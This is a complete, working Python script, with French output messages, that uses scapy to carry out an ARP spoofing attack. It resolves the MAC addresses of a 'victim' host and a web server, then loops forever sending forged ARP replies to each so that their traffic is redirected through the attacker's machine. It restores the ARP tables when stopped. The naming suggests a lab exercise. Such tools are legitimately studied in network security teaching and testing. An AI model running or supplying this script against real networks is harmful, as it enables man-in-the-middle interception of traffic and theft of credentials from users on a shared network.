#!/usr/bin/env python3
import sys
import time
from scapy.all import ARP, Ether, sendp, srp, conf

conf.verb = 0

def get_mac(ip, iface):
    ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip), iface=iface, timeout=2)
    for _, rcv in ans:
        return rcv[Ether].src
    return None

def spoof(target_ip, target_mac, spoof_ip, iface):
    pkt = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=spoof_ip)
    sendp(pkt, iface=iface)

def restore(dest_ip, dest_mac, src_ip, src_mac, iface):
    pkt = Ether(dst=dest_mac) / ARP(op=2, pdst=dest_ip, hwdst=dest_mac, psrc=src_ip, hwsrc=src_mac)
    sendp(pkt, iface=iface, count=4)

if __name__ == "__main__":
    if len(sys.argv) != 4:
        print("Usage: python3 arp_spoof.py <IP_victime_c1> <IP_serveur_web> <interface>")
        sys.exit(1)

    ip_c1, ip_web, iface = sys.argv[1], sys.argv[2], sys.argv[3]
    mac_c1 = get_mac(ip_c1, iface)
    mac_web = get_mac(ip_web, iface)

    if not mac_c1 or not mac_web:
        print("[!] Impossible de résoudre les adresses MAC cibles.")
        sys.exit(1)

    print(f"[*] Démarrage ARP Spoofing sur {iface} : {ip_c1} ({mac_c1}) <-> {ip_web} ({mac_web})")
    packets_sent = 0
    try:
        while True:
            spoof(ip_c1, mac_c1, ip_web, iface)
            spoof(ip_web, mac_web, ip_c1, iface)
            packets_sent += 2
            print(f"\r[+] Paquets ARP forgés envoyés : {packets_sent}", end="", flush=True)
            time.sleep(1)
    except KeyboardInterrupt:
        print("\n[*] Arrêt de l'attaque et restauration des tables ARP...")
        restore(ip_c1, mac_c1, ip_web, mac_web, iface)
        restore(ip_web, mac_web, ip_c1, mac_c1, iface)
